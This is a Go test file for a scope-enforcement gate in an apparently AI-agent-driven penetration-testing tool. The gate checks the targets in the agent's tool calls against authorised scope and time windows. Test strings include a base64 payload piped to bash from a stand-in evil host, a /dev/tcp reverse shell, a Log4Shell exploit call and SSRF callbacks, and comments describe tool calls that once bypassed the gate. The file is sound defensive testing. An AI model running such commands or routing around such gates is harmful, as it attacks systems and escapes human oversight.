package intercept

import (
	"context"
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/lin9527ya/blade/db"
)

func TestExtractTargets(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{"url with query", `curl -s "https://api.example.com/v1/orders?page=1"`, []string{"api.example.com"}},
		{"bare ipv4", "nmap -sV -p1-100 10.0.0.5", []string{"10.0.0.5"}},
		{"loopback and proxy skipped", "curl http://127.0.0.1:8788/health && ping localhost && curl http://[::1]:80/", nil},
		{"multi-label cn domain", "ffuf -u https://shop.example.com.cn/FUZZ -w wl.txt", []string{"shop.example.com.cn"}},
		{"filenames are not targets", "node scripts/build.js && cat config.json && rm a.bak", nil},
		{"cidr kept, invalid ip dropped", "ping -c1 10.0.0.0/24; ping 999.1.1.1", []string{"10.0.0.0/24"}},
		{"ipv6 in url", "curl http://[2001:db8::1]:8080/x", []string{"2001:db8::1"}},
		{"dedupe and strip port", "curl https://a.example.com:8443/x && curl https://a.example.com/y", []string{"a.example.com"}},
		{"empty", "", nil},
	}
	for _, tc := range cases {
		got := ExtractTargets(tc.cmd)
		if len(got) != len(tc.want) {
			t.Fatalf("%s: got %v want %v", tc.name, got, tc.want)
		}
		for i := range got {
			if got[i] != tc.want[i] {
				t.Fatalf("%s: got %v want %v", tc.name, got, tc.want)
			}
		}
	}
}

// TestShellCommandOfExtractsNetworkTargets pins the tool-name → target-surface
// dispatch. This is the layer the RoE gate actually consumes, and the layer that
// was silently absent for run_execution and WebFetch: both carry a network target
// (command / url) but had no case here, so CheckScope saw an empty surface and
// returned early — the authorization boundary never ran for them.
//
// 纯函数断言，不依赖数据库：intercept 包不引 DB 夹具，而这一层本来就不需要库。
func TestShellCommandOfExtractsNetworkTargets(t *testing.T) {
	cases := []struct {
		name     string
		tool     string
		input    string
		wantHost string // "" = 该工具不承载可抽取的目标
	}{
		{
			"run_execution carries a long scan command",
			"run_execution",
			`{"command":"nmap -sV -p- 8.8.8.8","description":"长扫描"}`,
			"8.8.8.8",
		},
		{
			"run_execution command with url",
			"run_execution",
			`{"command":"nuclei -u https://evil.example.com","timeout_ms":60000}`,
			"evil.example.com",
		},
		{"WebFetch carries the target url", "WebFetch", `{"url":"https://evil.example.com/x","extract":true}`, "evil.example.com"},
		{"Bash still works", "Bash", `{"command":"curl https://evil.example.com/x"}`, "evil.example.com"},
		{"shell_open still works", "shell_open", `{"command":"nmap 8.8.8.8"}`, "8.8.8.8"},
		{"shell_send still works", "shell_send", `{"text":"curl http://8.8.8.8/x"}`, "8.8.8.8"},
		{
			// loot_exec 的命令本身通常不含目标地址（"id; uname -a"），目标在 host 字段里。
			// 只看 command 就会让这条工具绕过 RoE——所以必须把 host 一起交给判定。
			"loot_exec carries the host, not just the command",
			"loot_exec",
			`{"loot_id":3,"host":"evil.example.com","command":"id; uname -a"}`,
			"evil.example.com",
		},
		{
			"foothold_exec carries the host too",
			"foothold_exec",
			`{"foothold_id":4,"host":"evil.example.com","command":"id"}`,
			"evil.example.com",
		},
		{
			"tunnel_open carries the jump host",
			"tunnel_open",
			`{"foothold_id":5,"host":"evil.example.com"}`,
			"evil.example.com",
		},
		{
			"cve_exploit carries target + args",
			"cve_exploit",
			`{"cve_id":"CVE-2021-44228","asset_id":3,"target":"https://evil.example.com/","args":["--x","1.2.3.4"]}`,
			"evil.example.com",
		},
		{"non-network tool yields nothing", "insert_assets", `{"host":"evil.example.com"}`, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			surface := shellCommandOf(tc.tool, []byte(tc.input))
			hits := ExtractTargets(surface)
			if tc.wantHost == "" {
				if len(hits) != 0 {
					t.Fatalf("%s: expected no extractable target, got %v", tc.tool, hits)
				}
				return
			}
			for _, h := range hits {
				if h == tc.wantHost {
					return
				}
			}
			t.Fatalf("%s: target %q not extracted from surface %q (got %v) — RoE gate would pass this call",
				tc.tool, tc.wantHost, surface, hits)
		})
	}
}

// TestCVEToolIsActionRegistered：cve_exploit 会执行库内脚本，必须同时进入
// builtinActionTools（停机/时间窗/RoE）与 defaultEnabledTools（规则/裁判）。
func TestCVEToolIsActionRegistered(t *testing.T) {
	if !builtinActionTools["cve_exploit"] {
		t.Fatal("cve_exploit 未注册为动作类：可绕过停机开关/时间窗/RoE")
	}
	found := false
	for _, n := range defaultEnabledTools {
		if n == "cve_exploit" {
			found = true
			break
		}
	}
	if !found {
		t.Fatal("cve_exploit 未进入 defaultEnabledTools：破坏性/外泄规则与裁判看不到它")
	}
}

// TestScopeGateSeesOutOfScopeTargetFromRunExecution is the regression for the
// escape chain: worker 段 [D] steers nmap/nuclei/ffuf into run_execution, so a
// deny-mode task must be able to see (and therefore gate) the target carried by
// that tool. Composes the same two pure steps CheckScope runs before its DB
// lookup — if this yields the out-of-scope host, CheckScope reaches its scope
// comparison instead of returning early.
func TestScopeGateSeesOutOfScopeTargetFromRunExecution(t *testing.T) {
	scope := usableScope([]db.TaskScope{
		{Kind: "root_domain", Domain: "inscope.com.com"},
		{Kind: "cidr", Net: "10.0.0.0/24"},
	})

	cases := []struct {
		tool    string
		input   string
		want    string // 门必须看见的目标
		inScope bool
	}{
		{"run_execution", `{"command":"nmap -sV -p- 8.8.8.8","description":"扫描"}`, "8.8.8.8", false},
		{"run_execution", `{"command":"ffuf -u https://api.inscope.com.com/FUZZ"}`, "api.inscope.com.com", true},
		{"WebFetch", `{"url":"https://evil.example.com/x"}`, "evil.example.com", false},
		{"WebFetch", `{"url":"https://inscope.com.com/x"}`, "inscope.com.com", true},
	}
	for _, tc := range cases {
		t.Run(tc.tool+" "+tc.want, func(t *testing.T) {
			hits := ExtractTargetsDetailed(shellCommandOf(tc.tool, []byte(tc.input)))
			found := false
			for _, h := range hits {
				if h.Value == tc.want {
					found = true
				}
			}
			if !found {
				t.Fatalf("%s: gate never sees %q — it would pass this call in deny mode", tc.tool, tc.want)
			}
			if got := targetInScope(scope, tc.want); got != tc.inScope {
				t.Fatalf("targetInScope(%q) = %v, want %v", tc.want, got, tc.inScope)
			}
		})
	}
}

// TestDefaultEnabledToolsCoverRunExecution pins the other half of the fix:
// run_execution must also enter the rule + judge surface. The RoE gate no longer
// depends on this list (guard.applyIntercept runs it first), but a tool missing
// here loses destructive/exfil rule coverage entirely.
func TestDefaultEnabledToolsCoverRunExecution(t *testing.T) {
	for _, want := range []string{"Bash", "run_execution", "WebFetch"} {
		found := false
		for _, n := range defaultEnabledTools {
			if n == want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("%q missing from defaultEnabledTools — it would skip the rule and judge surface", want)
		}
	}
}

// loot_exec / foothold_exec 会直接连目标，漏登记等于让拦截规则与裁判都看不清它们。
func TestDefaultEnabledToolsCoverLootExec(t *testing.T) {
	for _, want := range []string{"loot_exec", "foothold_exec", "tunnel_open"} {
		found := false
		for _, n := range defaultEnabledTools {
			if n == want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("%s missing from defaultEnabledTools — 拦截规则/裁判会跳过它", want)
		}
	}
}

func TestTargetInScope(t *testing.T) {
	rows := usableScope([]db.TaskScope{
		{Kind: "root_domain", Domain: "example.com"},
		{Kind: "ip", Value: "10.0.0.5"},
		{Kind: "cidr", Net: "10.0.0.0/24"},
		{Kind: "keyword", Value: "shop"},
		{Kind: "company", Value: "acme"}, // not host-matchable
		{Kind: "icp", Value: "京ICP0001"}, // not host-matchable
	})
	cases := []struct {
		target string
		want   bool
	}{
		{"example.com", true},
		{"api.example.com", true},
		{"notexample.com", false},
		{"10.0.0.5", true},     // ip row
		{"10.0.0.6", true},     // not the ip row, but inside the scope cidr
		{"10.0.0.9", true},     // inside scope cidr
		{"10.0.1.1", false},    // outside scope cidr
		{"10.0.0.0/25", true},  // target cidr fully inside scope cidr
		{"10.0.0.0/16", false}, // bigger than the scope cidr
		{"myshop.cn", true},    // keyword substring
		{"other.cn", false},
	}
	for _, tc := range cases {
		if got := targetInScope(rows, tc.target); got != tc.want {
			t.Fatalf("%s: got %v want %v", tc.target, got, tc.want)
		}
	}
}

func TestUsableScopeFiltersUnmatchableKinds(t *testing.T) {
	rows := usableScope([]db.TaskScope{
		{Kind: "company", Value: "acme"},
		{Kind: "icp", Value: "京ICP0001"},
		{Kind: "ip", Value: "  "},
		{Kind: "root_domain", Domain: "example.com"},
	})
	if len(rows) != 1 || rows[0].Domain != "example.com" {
		t.Fatalf("unexpected usable rows: %+v", rows)
	}
}

func TestScopeModeEnvOverride(t *testing.T) {
	i := &Interceptor{}
	t.Setenv("BLADE_SCOPE_ENFORCEMENT", "deny")
	if got := i.ScopeMode(); got != "deny" {
		t.Fatalf("got %q want deny", got)
	}
	t.Setenv("BLADE_SCOPE_ENFORCEMENT", "off")
	if got := i.ScopeMode(); got != "off" {
		t.Fatalf("got %q want off", got)
	}
}

// TestScopeModeDefaultsToAsk 钉住缺省值：既没有 env 覆盖、也没有保存过 setting 时取 **ask**。
//
// 默认 off 意味着越界调用**静默放行**——agent 走出任务授权范围时没有任何人被告知，而这恰是最
// 该被看见的一件事。ask 让越界先落到人手里（宁停勿越）。这条缺省值决定了一个实例的默认安全姿态，
// 值得钉死；同时断言显式保存的值仍然优先（用户能改回去）。
func TestScopeModeDefaultsToAsk(t *testing.T) {
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skipf("no database config (%v) — skipping", err)
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v) — skipping", err)
	}
	defer d.Close()

	// 清掉环境覆盖：本用例测的是「setting 也没保存过」这条缺省路径。
	t.Setenv("BLADE_SCOPE_ENFORCEMENT", "")

	old, had, err := d.GetSetting(SettingScopeMode)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { // defer 晚于上面的 d.Close() 注册，因而先执行——池子还活着
		if had {
			_ = d.SetSetting(SettingScopeMode, old)
			return
		}
		_, _ = d.Exec(`DELETE FROM settings WHERE key=$1`, SettingScopeMode)
	}()
	if _, err := d.Exec(`DELETE FROM settings WHERE key=$1`, SettingScopeMode); err != nil {
		t.Fatal(err)
	}

	i := New(d)
	if got := i.ScopeMode(); got != "ask" {
		t.Fatalf("缺省 ScopeMode() = %q，want ask（off 会让越界调用静默放行）", got)
	}

	if err := d.SetSetting(SettingScopeMode, "off"); err != nil {
		t.Fatal(err)
	}
	if got := i.ScopeMode(); got != "off" {
		t.Fatalf("显式保存 off 后 ScopeMode() = %q，want off", got)
	}
}

// TestExtractTargetsDetailedDecodesObfuscation pins the P12 anti-obfuscation
// pass: percent-encoded and one-level base64 targets are still extracted, with
// their source labelled for the audit trail; binary base64 noise is rejected.
func TestExtractTargetsDetailedDecodesObfuscation(t *testing.T) {
	// 百分号编码的 URL → 1 轮解码后可见，来源标注 raw 与 decoded 并存
	hits := ExtractTargetsDetailed(`curl "http://%65%76%69%6c%2e%65%78%61%6d%70%6c%65/x"`)
	byValue := map[string]string{}
	for _, h := range hits {
		byValue[h.Value] = h.Source
	}
	if src, ok := byValue["evil.example"]; !ok || src != "percent_decoded:1" {
		t.Fatalf("percent-encoded target not extracted: %+v", hits)
	}

	// base64 段（echo <b64> | base64 -d | bash）
	hits = ExtractTargetsDetailed(`echo aHR0cDovL2V2aWwuZXhhbXBsZS5jb20vc2hlbGw= | base64 -d | bash`)
	found := false
	for _, h := range hits {
		if h.Value == "evil.example.com" && h.Source == "base64" {
			found = true
		}
	}
	if !found {
		t.Fatalf("base64 target not extracted: %+v", hits)
	}

	// 纯二进制/噪声 base64 不得被当成目标来源（解出乱码或没有 url/域名标记即丢弃）
	if got := decodeBase64Segments(`echo AAAAAAAAAAAAAAAAAAAAAAAAAAAA | base64 -d`); len(got) != 0 {
		t.Fatalf("binary base64 noise must be rejected: %v", got)
	}

	// 明文行为不回归
	if got := ExtractTargets(`curl https://plain.example.com/x`); len(got) != 1 || got[0] != "plain.example.com" {
		t.Fatalf("plain extraction regressed: %v", got)
	}
}

// setSetting 把某个设置临时改成给定值，返回还原函数（原来是"没设过"就删掉）。
func setSetting(t *testing.T, d *db.DB, key, val string) func() {
	t.Helper()
	old, had, err := d.GetSetting(key)
	if err != nil {
		t.Fatal(err)
	}
	if err := d.SetSetting(key, val); err != nil {
		t.Fatal(err)
	}
	return func() {
		if had {
			_ = d.SetSetting(key, old)
			return
		}
		_, _ = d.Exec(`DELETE FROM settings WHERE key=$1`, key)
	}
}

// 作业时间窗要在判定路径上真的拦下来，而且**排在目标判定之前**——窗口外根本不该发起动作，
// 与目标在不在范围内无关（本用例刻意不铺任何 task_scope 行，拦它只能是时间）。
//
// 时钟是注入的：窗口判定的全部正确性在于"某一时刻在不在区间内"，不注入就只能写靠真实时间
// 碰运气的用例。
func TestScopeGateBlocksOutsideWindow(t *testing.T) {
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skipf("no database config (%v) — skipping", err)
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v) — skipping", err)
	}
	defer d.Close()

	t.Setenv("BLADE_SCOPE_ENFORCEMENT", "") // 走 setting，不走 env 覆盖
	defer setSetting(t, d, SettingScopeMode, "deny")()
	defer setSetting(t, d, SettingScopeHours, "09:00-18:00")()
	i := New(d)

	cmd := json.RawMessage(`{"command":"nmap evil.example"}`)

	oldNow := scopeNow
	defer func() { scopeNow = oldNow }()

	// 23:30 在窗口外 → 拦，理由点明是时间窗。
	scopeNow = func() time.Time { return time.Date(2026, 10, 15, 23, 30, 0, 0, time.Local) }
	dec, hit := i.CheckScope(context.Background(), 1, "Bash", cmd)
	if !hit {
		t.Fatal("窗口外本该被拦")
	}
	if dec.Action != "deny" {
		t.Errorf("该按 scope 模式 deny 裁决，得到 %q", dec.Action)
	}
	if !strings.Contains(dec.RuleName, "时间窗") {
		t.Errorf("裁决理由该点明时间窗，得到 %q", dec.RuleName)
	}

	// 10:00 在窗口内 → 不因时间被拦（本用例没有范围行，走到目标判定后自然放行）。
	scopeNow = func() time.Time { return time.Date(2026, 10, 15, 10, 0, 0, 0, time.Local) }
	if _, hit := i.CheckScope(context.Background(), 1, "Bash", cmd); hit {
		t.Fatal("窗口内不该因时间被拦")
	}
}

// 窗口设置写错时**如实拒绝并说清怎么改**，不静默当成"不限时"——一条写错的窗口若静默失效，
// 恰恰是客户验收时要核对的那一项无声消失（同 P12「范围读不出来时不放行」）。
func TestScopeGateFailsLoudOnBadWindow(t *testing.T) {
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skipf("no database config (%v) — skipping", err)
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v) — skipping", err)
	}
	defer d.Close()

	t.Setenv("BLADE_SCOPE_ENFORCEMENT", "")
	defer setSetting(t, d, SettingScopeMode, "deny")()
	defer setSetting(t, d, SettingScopeHours, "9 点到 6 点")() // 写给人看的话，不是格式
	i := New(d)

	dec, hit := i.CheckScope(context.Background(), 1, "Bash", json.RawMessage(`{"command":"nmap evil.example"}`))
	if !hit {
		t.Fatal("窗口格式错时该如实拦下，而不是当成不限时放行")
	}
	if dec.Action != "ask" {
		t.Errorf("格式错属于「无从判定」，该 ask 交给人，得到 %q", dec.Action)
	}
	for _, want := range []string{"时间窗", "09:00-18:00"} { // 要说清是哪个设置、以及正确写法长什么样
		if !strings.Contains(dec.Message, want) {
			t.Errorf("消息该点明 %q：%s", want, dec.Message)
		}
	}
}

// shell 变量不能把主机名污染成越界目标。
//
// VPS 实测：`curl https://games-island.eu$p`（$p 是路径）被抽成主机
// `games-island.eu$p`，与任何 task_scope 行都不匹配，于是完全合法的请求被判「越界」
// 并要求审批；`$h` / `${h}` 同理。主机名不可能包含 shell 展开字符，遇到就截断；
// 整段都由变量构成时无法静态判定，按「抽不出目标」处理（不拦），而不是判越界。
func TestExtractTargetsIgnoresShellVariables(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{
			"变量作为路径后缀",
			`curl -s -o /dev/null -w "%{http_code}" "https://games-island.eu$p"`,
			[]string{"games-island.eu"},
		},
		{
			"循环变量拼路径",
			`for p in /admin /login; do curl -s "https://games-island.eu$p"; done`,
			[]string{"games-island.eu"},
		},
		{
			"同命令内的变量赋值可展开",
			`h=games-island.eu; curl -s "https://$h/"`,
			[]string{"games-island.eu"},
		},
		{
			"整段由变量构成 → 抽不出，不拦",
			`curl -s "https://${h}/x"`,
			nil,
		},
		{
			"变量存整条 URL 可展开",
			`url="https://games-island.eu"; curl -s "$url/admin"`,
			[]string{"games-island.eu"},
		},
	}
	for _, tc := range cases {
		got := ExtractTargets(tc.cmd)
		if len(got) != len(tc.want) {
			t.Fatalf("%s: got %v want %v", tc.name, got, tc.want)
		}
		for i := range got {
			if got[i] != tc.want[i] {
				t.Fatalf("%s: got %v want %v", tc.name, got, tc.want)
			}
		}
	}
}

func TestExtractTargetsIgnoresUserAgentVersionsButKeepsRealIPs(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{
			"chrome user-agent in curl command",
			`cd /opt/blade/data/tasks/2/i1539 && UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36" && for u in "https://betatestingtools.argaam.com/content/updatemenu" "https://betatesting.argaam.com/ar/content/updatemenu"; do echo "=== $u"; curl -s -k -m 40 -o "p_$(echo $u | md5sum | cut -c1-8).html" -w "status=%{http_code} bytes=%{size_download} time=%{time_total}\n" -A "$UA" "$u"; sleep 1.6; done`,
			[]string{"betatestingtools.argaam.com", "betatesting.argaam.com"},
		},
		{
			"other browser and oid versions ignored",
			`curl -A "Edg/121.0.2277.83 CriOS/120.0.6099.119 Dalvik/2.1.0.0 OpenSSL/3.0.11.0" "https://api.example.com/v1" && echo 1.3.6.1.4.1`,
			[]string{"api.example.com"},
		},
		{
			"percent-encoded user-agent ignored",
			`curl "https://api.example.com/q?ua=Chrome%2F120.0.0.0"`,
			[]string{"api.example.com"},
		},
		{
			"real bare ip and cidr still extracted",
			`nmap 120.0.0.0 && nmap 120.0.0.0/24`,
			[]string{"120.0.0.0", "120.0.0.0/24"},
		},
		{
			"dev tcp reverse shell ip still extracted",
			`bash -c 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'`,
			[]string{"10.0.0.5"},
		},
		{
			"ip inside url path or with port still extracted",
			`curl http://example.com/proxy/10.0.0.5 && curl fake/10.0.0.5:8080 && curl -A "http://169.254.169.254/" https://api.example.com/`,
			[]string{"example.com", "169.254.169.254", "api.example.com", "10.0.0.5"},
		},
	}
	for _, tc := range cases {
		got := ExtractTargets(tc.cmd)
		if len(got) != len(tc.want) {
			t.Fatalf("%s: got %v want %v", tc.name, got, tc.want)
		}
		for i := range got {
			if got[i] != tc.want[i] {
				t.Fatalf("%s: got %v want %v", tc.name, got, tc.want)
			}
		}
	}
}

// 无可用 task_scope 行的老任务：默认 compat 不阻塞自主探索；显式 strict 才转人工确认。
func TestScopeEmptyPolicyCompatVsStrict(t *testing.T) {
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skipf("no database config (%v) — skipping", err)
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v) — skipping", err)
	}
	defer d.Close()

	t.Setenv("BLADE_SCOPE_ENFORCEMENT", "")
	defer setSetting(t, d, SettingScopeMode, "ask")()
	defer setSetting(t, d, SettingScopeHours, "")()
	defer setSetting(t, d, SettingScopeEmptyPolicy, "compat")()
	i := New(d)

	task, err := d.CreateTaskWithOptions("scope-empty-policy-test", "goal", db.TaskCreateOptions{})
	if err != nil {
		t.Fatalf("create task: %v", err)
	}
	defer d.DeleteTask(task.ID)

	cmd := json.RawMessage(`{"command":"curl -s https://evil.example/"}`)
	// 默认 compat：没有范围行时不拦住。
	_, _ = d.Exec(`DELETE FROM settings WHERE key=$1`, SettingScopeEmptyPolicy)
	if dec, hit := i.CheckScope(context.Background(), task.ID, "Bash", cmd); hit {
		t.Fatalf("compat 默认不应拦截无范围行任务，得到 %+v", dec)
	}
	// strict：无法证明在范围内 -> ask 人工。
	if err := d.SetSetting(SettingScopeEmptyPolicy, "strict"); err != nil {
		t.Fatal(err)
	}
	i.InvalidateTaskScope(task.ID)
	dec, hit := i.CheckScope(context.Background(), task.ID, "Bash", cmd)
	if !hit || dec.Action != "ask" {
		t.Fatalf("strict 应转人工确认，得到 hit=%v dec=%+v", hit, dec)
	}
	if !strings.Contains(dec.Message, "没有可用的授权范围") {
		t.Fatalf("strict 消息应说明缺范围：%s", dec.Message)
	}
}

// 越界台账：范围外 deny/ask 记录一条 scope_gate；范围内与 mode=off 不记录。
func TestScopeGateRecordsViolation(t *testing.T) {
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skipf("no database config (%v) — skipping", err)
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v) — skipping", err)
	}
	defer d.Close()

	t.Setenv("BLADE_SCOPE_ENFORCEMENT", "")
	defer setSetting(t, d, SettingScopeMode, "deny")()
	defer setSetting(t, d, SettingScopeHours, "")()
	defer setSetting(t, d, SettingScopeEmptyPolicy, "compat")()
	i := New(d)

	task, err := d.CreateTaskWithOptions("scope-violation-ledger", "goal", db.TaskCreateOptions{})
	if err != nil {
		t.Fatalf("create task: %v", err)
	}
	defer d.DeleteTask(task.ID)
	if _, err := d.Assets().AddAgentScope(task.ID, "root_domain", "inscope.com", "test", "manual"); err != nil {
		t.Fatalf("add scope: %v", err)
	}
	i.InvalidateTaskScope(task.ID)

	// Out-of-scope call is denied and recorded.
	dec, hit := i.CheckScope(context.Background(), task.ID, "Bash", json.RawMessage(`{"command":"curl -s https://evil.example/"}`))
	if !hit || dec.Action != "deny" {
		t.Fatalf("out-of-scope should be denied: hit=%v dec=%+v", hit, dec)
	}
	rows, err := d.ListScopeViolations(task.ID, 10)
	if err != nil {
		t.Fatal(err)
	}
	if len(rows) != 1 || rows[0].Kind != "scope_gate" || !strings.Contains(rows[0].Target, "evil.example") || !strings.Contains(rows[0].Detail, "decision=deny") {
		t.Fatalf("violation not recorded correctly: %+v", rows)
	}

	// In-scope call is allowed and adds no ledger row.
	if dec, hit := i.CheckScope(context.Background(), task.ID, "Bash", json.RawMessage(`{"command":"curl -s https://api.inscope.com/"}`)); hit {
		t.Fatalf("in-scope call should not be gated: %+v", dec)
	}
	if rows, _ := d.ListScopeViolations(task.ID, 10); len(rows) != 1 {
		t.Fatalf("in-scope call added violation rows: %+v", rows)
	}

	// mode=off allows and adds no ledger row.
	if err := d.SetSetting(SettingScopeMode, "off"); err != nil {
		t.Fatal(err)
	}
	if _, hit := i.CheckScope(context.Background(), task.ID, "Bash", json.RawMessage(`{"command":"curl -s https://evil2.example/"}`)); hit {
		t.Fatal("mode=off should not gate")
	}
	if rows, _ := d.ListScopeViolations(task.ID, 10); len(rows) != 1 {
		t.Fatalf("mode=off added violation rows: %+v", rows)
	}
}

func TestOASTHostCheckerExemptsOnlyConfiguredCallbacks(t *testing.T) {
	i := New(nil)
	if i.isOASTCallbackHost("myroom.requestrepo.com") {
		t.Fatal("nil checker must not exempt any host")
	}
	i.SetOASTHostChecker(func(host string) bool {
		h := strings.ToLower(strings.TrimSuffix(host, "."))
		return h == "myroom.requestrepo.com" || strings.HasSuffix(h, ".myroom.requestrepo.com")
	})
	if !i.isOASTCallbackHost("myroom.requestrepo.com") || !i.isOASTCallbackHost("tok123.myroom.requestrepo.com") {
		t.Fatal("configured OAST callback host should be exempted")
	}
	if i.isOASTCallbackHost("otherroom.requestrepo.com") {
		t.Fatal("unrelated requestrepo subdomain must NOT be exempted")
	}

	// If Postgres is available, also verify end-to-end CheckScope with SSRF payload carrying OAST callback URL.
	dsn, _, err := db.DSN()
	if err != nil {
		return
	}
	d, err := db.Open(dsn)
	if err != nil {
		return
	}
	defer d.Close()

	t.Setenv("BLADE_SCOPE_ENFORCEMENT", "")
	defer setSetting(t, d, SettingScopeMode, "deny")()
	defer setSetting(t, d, SettingScopeHours, "")()
	i = New(d)
	i.SetOASTHostChecker(func(host string) bool {
		h := strings.ToLower(strings.TrimSuffix(host, "."))
		return h == "myroom.requestrepo.com" || strings.HasSuffix(h, ".myroom.requestrepo.com")
	})
	task, err := d.CreateTaskWithOptions("oast-scope-exempt", "goal", db.TaskCreateOptions{})
	if err != nil {
		t.Fatalf("create task: %v", err)
	}
	defer d.DeleteTask(task.ID)
	if _, err := d.Assets().AddAgentScope(task.ID, "root_domain", "inscope.com", "test", "manual"); err != nil {
		t.Fatalf("add scope: %v", err)
	}
	i.InvalidateTaskScope(task.ID)

	// In-scope target + authorized OAST callback URL -> allowed.
	ssrfCmd := json.RawMessage(`{"command":"curl -s 'https://api.inscope.com/fetch?url=http://myroom.requestrepo.com/a1b2c3d4e5'"}`)
	if dec, hit := i.CheckScope(context.Background(), task.ID, "Bash", ssrfCmd); hit {
		t.Fatalf("in-scope request carrying authorized OAST callback should be allowed: %+v", dec)
	}
	// In-scope target + unrelated requestrepo subdomain -> still denied.
	badOASTCmd := json.RawMessage(`{"command":"curl -s 'https://api.inscope.com/fetch?url=http://otherroom.requestrepo.com/a1b2c3d4e5'"}`)
	if dec, hit := i.CheckScope(context.Background(), task.ID, "Bash", badOASTCmd); !hit || dec.Action != "deny" {
		t.Fatalf("unrelated requestrepo subdomain must still be denied: hit=%v dec=%+v", hit, dec)
	}
}
